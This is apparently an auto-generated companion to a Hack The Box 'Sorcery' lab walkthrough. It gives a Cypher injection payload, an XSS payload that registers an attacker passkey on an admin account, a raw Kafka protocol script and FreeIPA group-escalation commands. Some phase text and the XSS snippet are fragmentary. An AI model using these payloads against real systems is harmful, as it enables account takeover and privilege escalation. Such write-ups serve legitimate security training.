# Sorcery

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F951AFE777FAD49B`
> Repository: momenbasel/htb-writeups
> Original path: machines/insane/Sorcery/README.md
> Source: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/insane/Sorcery/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hack The Box
**Difficulty:** insane

## Description

Sorcery is a four-stage Insane chain across modern application layers: 1. Cypher Injection in a Neo4j-backed graph application 2. XSS in Passkey (WebAuthn) Registration to attach an attacker-controlled authenticator to a privileged account 3. Kafka Wire Protocol exploitation for inter-service pivot 4. FreeIPA misconfiguration / privilege escalation for root Each layer is independently rare; chained together they make Sorcery one of the most realistic enterprise-targeting Insane boxes HTB has shipped.

## Concept

Sorcery is a four-stage Insane chain across modern application layers: 1. Cypher Injection in a Neo4j-backed graph application 2. XSS in Passkey (WebAuthn) Registration to attach an attacker-controlled authenticator to a privileged account 3. Kafka Wire Protocol exploitation for inter-service pivot 4. FreeIPA misconfiguration / privilege escalation for root Each layer is independently rare; chained together they make Sorcery one of the most realistic enterprise-targeting Insane boxes HTB has shipped.

## Objective

Reproduce the documented solution for Sorcery and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/2 snippets parsed; none executed.

## Indicators

- Cypher injection in Neo4j (MATCH (u {name: '$input'}) -> escape with '})RETURN u UNION MATCH ...)
- Neo4j LOAD CSV FROM for arbitrary HTTP fetch / SSRF
- WebAuthn registration XSS - inject script into the credential-name field, executed in admin context when the admin reviews registered passkeys
- Stealing the WebAuthn registration ceremony to register an attacker authenticator on the admin account
- Kafka wire protocol crafting (ApiVersions, Produce, Fetch) to bypass HTTP gateways
- Kafka consumer abuse to read internal service messages
- FreeIPA privilege escalation - HBAC misconfig, sudo rules referencing IPA groups, ipa-getkeytab extraction

## Tools

python

## Phases

### exploitation: 1. Cypher Injection

App lookup endpoint: Translates server-side to: Inject with closing quote + UNION: Dump the secrets node, revealing registration tokens and user enumeration.

Documented artifact:
GET /api/wizard?name=Merlin

**Expected:** revealing registration tokens and user enumeration.

### exploitation: 1. Cypher Injection (command 2)

App lookup endpoint: Translates server-side to: Inject with closing quote + UNION: Dump the secrets node, revealing registration tokens and user enumeration.

Documented artifact:
MATCH (w:Wizard {name: 'Merlin'}) RETURN w

**Expected:** revealing registration tokens and user enumeration.

### exploitation: 1. Cypher Injection (command 3)

App lookup endpoint: Translates server-side to: Inject with closing quote + UNION: Dump the secrets node, revealing registration tokens and user enumeration.

Documented artifact:
?name=Merlin'}) RETURN w UNION MATCH (n) WHERE n:Secret RETURN n //

**Expected:** revealing registration tokens and user enumeration.

### analysis: 2. WebAuthn Passkey Registration XSS

Admin reviews registered passkeys at /admin/passkeys. The credential.name field is rendered without sanitisation. Register a credential with name: When the admin loads the page, their browser registers an attacker-controlled authenticator on the admin account. Log in as admin with the attacker passkey.

Documented artifact:
r.json()).then(c=>{
  // c contains the challenge - forge an attacker authenticator response
  navigator.credentials.create({publicKey:{...c, user:{id:Uint8Array.from('admin'.split('').map(c=>c.charCodeAt(0))), name:'admin', displayName:'admin'}}})
  .then(cred=>fetch('/api/admin/webauthn/register/complete',{method:'POST',body:JSON.stringify(cred)}))
})">

### lateral_movement: 3. Kafka Wire Protocol Pivot

Admin dashboard exposes a Kafka management UI. Direct Kafka broker (port 9092) is firewalled - but a thin HTTP proxy forwards bytes if the first byte matches the Kafka ApiVersions request opcode. Craft raw bytes: Enumerate topics, fetch messages from internal-creds topic, recover service-account credentials.

```python
import socket, struct
def kafka_req(api_key, api_version, correlation_id, client_id, payload=b''):
    body = struct.pack('>hhi', api_key, api_version, correlation_id)
    body += struct.pack('>h', len(client_id)) + client_id.encode()
    body += payload
    return struct.pack('>i', len(body)) + body

# ApiVersions (api_key=18)
s = socket.create_connection(('sorcery.htb', 8081))
s.send(kafka_req(18, 0, 1, 'pwn'))
print(s.recv(4096))
```

### privilege_escalation: 4. FreeIPA Privesc

Recovered service creds let you kinit into IPA:

```bash
kinit svc-app@SORCERY.HTB
ipa user-find
ipa hbacrule-show
sudo -l   # rule references 'sysadmin' IPA group
# Add yourself if WriteMember on the group:
ipa group-add-member sysadmin --users=svc-app
# Re-kinit and exploit sudo rule for root
```

## Lessons Learned

- Cypher injection is the Neo4j sibling of SQLi - identical mental model, almost no defensive tooling.
- WebAuthn / passkeys add a new XSS sink: the credential name field. The phishable step is registration, not authentication.
- Kafka over a "thin" gateway is one of the highest-impact lateral primitives in cloud-native stacks - raw wire-protocol fluency is becoming required for red teams.
- FreeIPA is the Linux AD - same exploitable design patterns (HBAC rules, sudo references to group names, service keytab extraction).
- An Insane box combines obscure layers; the technique inventory is the bottleneck, not exploitation skill.

## Source

- Repository: `momenbasel/htb-writeups`
- Path: `machines/insane/Sorcery/README.md`
- Commit: `a3a1efa73e3a935bc423941ac622fde48475b6c6`
- URL: https://github.com/momenbasel/htb-writeups/blob/a3a1efa73e3a935bc423941ac622fde48475b6c6/machines/insane/Sorcery/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
